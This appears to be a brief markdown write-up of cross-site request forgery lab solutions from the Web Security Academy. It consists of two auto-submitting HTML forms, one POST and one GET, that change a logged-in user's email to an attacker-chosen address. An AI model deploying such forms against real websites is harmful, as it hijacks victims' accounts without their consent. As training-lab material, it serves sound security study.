# Csrf

### When we changed our email
```html

<form class="login-form" name="change-email-form" action="https://0ae9009404a60f328011bcd90029000c.web-security-academy.net/my-account/change-email" method="POST">

 <input type="hidden" name="email" value="hacked@hacked.com">
</form>

<script>
document.forms[0].submit();
</script>

```

### The server does not validate the csrf in the request
```html
<form class="login-form" name="change-email-form" action="https://0a3f00bb03b314da80dfa432001300c6.web-security-academy.net/my-account/change-email" method="GET">
  <input type="hidden" name="email" value="hacked@hacked.com">
</form>

<script>
document.forms[0].submit();
</script>
```